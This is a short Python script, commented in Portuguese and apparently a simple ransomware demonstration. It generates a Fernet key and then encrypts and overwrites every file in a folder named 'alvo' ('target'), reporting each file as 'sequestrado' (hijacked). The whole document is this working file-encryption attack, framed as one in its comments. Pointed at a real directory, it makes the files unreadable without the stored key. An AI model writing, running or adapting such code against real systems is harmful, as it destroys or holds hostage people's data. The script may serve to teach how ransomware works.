import os
from cryptography.fernet import Fernet

# 1. GERAÇÃO DA CHAVE

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as key_file:
        key_file.write(chave)
    print("[+] Chave gerada com sucesso: chave.key")

# 2. FUNÇÃO DE CRIPTOGRAFIA
def encriptar_pasta(nome_pasta):
    # Carrega a chave gerada
    chave = open("chave.key", "rb").read()
    f = Fernet(chave)
    
    # Percorre os arquivos da pasta alvo
    for arquivo in os.listdir(nome_pasta):
        caminho = os.path.join(nome_pasta, arquivo)
        
        # Ignora pastas, foca apenas em arquivos
        if os.path.isfile(caminho):
            with open(caminho, "rb") as file:
                dados = file.read() # Lê os bytes originais
            
            # O "Sequestro": transforma dados em algo ilegível
            dados_criptografados = f.encrypt(dados)
            
            with open(caminho, "wb") as file:
                file.write(dados_criptografados)
            
            print(f"[*] Arquivo sequestrado: {arquivo}")


if __name__ == "__main__":
    # Primeiro geramos a chave (comente essa linha após a primeira execução se quiser manter a mesma chave)
    gerar_chave()
    
    # Agora atacamos a pasta alvo
    encriptar_pasta("alvo")
    print("\n[!] ALERTA: Todos os arquivos em 'alvo' foram criptografados!")